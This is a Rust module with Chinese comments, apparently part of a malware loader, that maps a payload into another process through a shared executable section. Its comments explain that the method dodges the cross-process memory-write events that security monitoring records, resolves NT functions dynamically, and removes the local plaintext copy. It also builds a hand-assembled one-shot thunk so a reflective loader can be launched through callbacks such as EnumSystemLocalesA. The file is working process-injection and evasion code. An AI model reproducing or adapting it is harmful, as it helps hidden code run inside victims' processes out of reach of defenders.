//! 用 section 映射把载荷放进目标进程
//!
//! 相比逐字节 RtlFillMemory：
//!   - 内核侧只有 NtCreateSection + NtMapViewOfSection 两三个事件，
//!     没有跨进程写内存（NtWriteVirtualMemory）记录
//!   - 不需要线程劫持来写入，稳定性好
//!
//! 生命周期说明：
//!   section 对象是内核对象，靠引用计数存活。目标进程的映射视图
//!   本身就是一份引用，所以 loader 退出、关闭所有本地句柄之后，
//!   目标里的内存依然有效。与 VirtualAllocEx 等价。

use crate::sys;
use std::ffi::c_void;

/// 结果：目标进程里的载荷地址，以及需要清理的句柄
pub struct Mapped {
    /// 载荷本身的可执行地址
    pub address: u64,
    /// 回调入口。带跳板时指向跳板，否则等于 address
    pub entry: u64,
    section: *mut c_void,
}

impl Mapped {
    /// 关闭本地 section 句柄。
    /// 目标进程的映射视图不受影响——它是独立的引用。
    pub fn close(&mut self) {
        if !self.section.is_null() {
            unsafe {
                let _ = crate::dynapi::nt_close()(self.section);
            }
            self.section = std::ptr::null_mut();
        }
    }
}

impl Drop for Mapped {
    fn drop(&mut self) {
        self.close();
    }
}

/// 一次性跳板的字节长度
const THUNK: usize = 24;

/// 生成一次性跳板：第一次调用跳到载荷，之后的调用直接返回。
///
/// 全部使用相对寻址，不依赖载荷的绝对地址，所以可以整块在本地拼好，
/// 不需要映射到目标后再跨进程回填（保住了「无跨进程写内存」这个特性）。
///
///   +0  80 3D .. .. .. .. 00   cmp  byte [rip+flag], 0   ; 已经跑过了？
///   +7  75 09                  jne  +9                    ; 是 -> ret
///   +9  C6 05 .. .. .. .. 01   mov  byte [rip+flag], 1    ; 置位，防重入
///   +16 EB 06                  jmp  +6                    ; -> 载荷
///   +18 C3                     ret                        ; 重复调用走到这里
///   +19 90                     nop
///   +20 00 00 00 00            flag（首次为 0）
///   +24 <载荷>
fn build_once_thunk() -> [u8; THUNK] {
    let mut t = [0u8; THUNK];
    let flag = 20usize;

    // cmp byte [rip+disp32], 0
    t[0] = 0x80;
    t[1] = 0x3D;
    t[2..6].copy_from_slice(&((flag as isize - 7) as i32).to_le_bytes());
    t[6] = 0x00;
    // jne +9  （跳到 +18 的 ret）
    t[7] = 0x75;
    t[8] = 9;
    // mov byte [rip+disp32], 1
    t[9] = 0xC6;
    t[10] = 0x05;
    t[11..15].copy_from_slice(&((flag as isize - 16) as i32).to_le_bytes());
    t[15] = 0x01;
    // jmp +6  （跳到 +24 的载荷）
    t[16] = 0xEB;
    t[17] = 6;
    // ret
    t[18] = 0xC3;
    // nop 对齐
    t[19] = 0x90;
    // flag 从 +20 开始，已经是 0
    t
}

/// 把 `data` 映射进 `h_process`，返回目标进程里的地址
///
/// `once` 为真时在载荷前面加一段跳板，让回调执行族只把载荷跑一次。
/// `EnumSystemLocalesA` 这类回调会对**每一个** locale 反复调用同一个函数指针
/// （本机约 200 次）。不返回的反射加载器会被反复重入，目标进程整体卡死。
pub fn map_into(h_process: *mut c_void, data: &[u8], executable: bool, once: bool) -> Option<Mapped> {
    if data.is_empty() {
        return None;
    }

    let thunk = if once { build_once_thunk() } else { [0u8; THUNK] };
    let skip = if once { THUNK } else { 0 };
    let total = skip + data.len();
    let size = ((total + 0xFFF) / 0x1000) * 0x1000;
    let mut section: *mut c_void = std::ptr::null_mut();
    let mut maximum_size = size as i64;

    // 1. 建一个匿名的 commit section。
    //    访问权限用最小集合（不用 SECTION_ALL_ACCESS，它含
    //    STANDARD_RIGHTS_REQUIRED，匿名 section 自映射会 ACCESS_DENIED）。
    //
    //    创建保护取 PAGE_EXECUTE_READWRITE：映射时的保护**不能强于**创建保护，
    //    所以创建时必须给到最终需要的强度。本地拷贝视图用较弱的 RW 是允许的。
    let status = unsafe {
        crate::dynapi::nt_create_section()(
            &mut section,
            sys::SECTION_MAP_READ | sys::SECTION_MAP_WRITE | sys::SECTION_MAP_EXECUTE,
            std::ptr::null_mut(),
            &mut maximum_size,
            sys::PAGE_EXECUTE_READWRITE_NT,
            sys::SEC_COMMIT,
            std::ptr::null_mut(),
        )
    };
    if status < 0 || section.is_null() {
        diag!(&format!(
            "section: NtCreateSection 失败 status=0x{:X} section={:?}",
            status, section
        ));
        return None;
    }
    diag!(&format!("section: NtCreateSection ok, size={}", size));

    // 2. 先映射到自己进程，把载荷拷进去（本地 memcpy，不跨进程）
    let mut local_view: *mut c_void = std::ptr::null_mut();
    let mut local_size = 0usize;
    let mut offset = 0i64;
    let status = unsafe {
        crate::dynapi::nt_map_view_of_section()(
            section,
            -1isize as *mut c_void, // 当前进程
            &mut local_view,
            0,
            0,
            &mut offset,
            &mut local_size,
            sys::VIEW_UNMAP_EXISTING,
            0, // allocation_type
            sys::PAGE_READWRITE_NT,
        )
    };
    if status < 0 || local_view.is_null() {
        diag!(&format!(
            "section: 本地 NtMapViewOfSection 失败 status=0x{:X}",
            status
        ));
        unsafe {
            let _ = crate::dynapi::nt_close()(section);
        }
        return None;
    }
    unsafe {
        if once {
            std::ptr::copy_nonoverlapping(thunk.as_ptr(), local_view as *mut u8, THUNK);
        }
        std::ptr::copy_nonoverlapping(
            data.as_ptr(),
            (local_view as *mut u8).add(skip),
            data.len(),
        );
    }

    // 3. 映射进目标进程
    let protect = if executable {
        sys::PAGE_EXECUTE_READWRITE_NT
    } else {
        sys::PAGE_READWRITE_NT
    };
    let mut remote_view: *mut c_void = std::ptr::null_mut();
    let mut remote_size = 0usize;
    let mut offset2 = 0i64;
    let status = unsafe {
        crate::dynapi::nt_map_view_of_section()(
            section,
            h_process,
            &mut remote_view,
            0,
            0,
            &mut offset2,
            &mut remote_size,
            sys::VIEW_UNMAP_EXISTING,
            0, // allocation_type
            protect,
        )
    };

    // 本地视图用完就撤掉，避免 loader 里留一份明文本地映射
    unsafe {
        let _ = crate::dynapi::nt_unmap_view_of_section()(-1isize as *mut c_void, local_view);
    }

    if status < 0 || remote_view.is_null() {
        diag!(&format!(
            "section: 目标 NtMapViewOfSection 失败 status=0x{:X} view={:?}",
            status, remote_view
        ));
        unsafe {
            let _ = crate::dynapi::nt_close()(section);
        }
        return None;
    }

    Some(Mapped {
        address: remote_view as u64 + skip as u64,
        // 带跳板时入口是跳板；否则就是载荷本身
        entry: remote_view as u64,
        section,
    })
}
